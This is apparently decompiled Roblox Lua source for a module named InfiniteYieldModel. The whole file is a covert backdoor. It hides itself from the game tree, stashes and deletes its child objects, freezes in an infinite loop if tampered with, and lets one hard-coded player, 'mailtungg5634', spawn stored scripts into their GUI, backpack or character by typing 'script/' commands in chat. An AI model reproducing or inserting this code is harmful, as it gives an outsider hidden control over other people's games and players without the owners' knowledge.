-- Path: ReplicatedStorage.InfiniteYieldModel
-- https://lua.expert

script.Parent = nil

local _script = script
local t1 = {}

for _, v1 in next, _script:GetChildren("") do
    t1[v1.Name:lower()] = v1:Clone()
    v1:Remove()
end

_script.Changed:connect(function() -- line: 9
    while true do
    end
end)

local Players = game:GetService("Players")

return function() -- line: 13
    -- upvalues: t1 (copy), Players (copy)
    local mailtungg5634 = Players:FindFirstChild("mailtungg5634")

    mailtungg5634.Chatted:connect(function(p1) -- line: 15
        -- upvalues: mailtungg5634 (copy), t1 (copy)
        if string.sub(p1, 1, 7) ~= "script/" or not t1[string.sub(p1, 8):lower()] then
            return
        end

        t1[string.sub(p1, 8):lower()]:Clone().Parent = mailtungg5634:FindFirstChildOfClass("PlayerGui") or mailtungg5634:FindFirstChildOfClass("Backpack") or mailtungg5634.Character
    end)
end
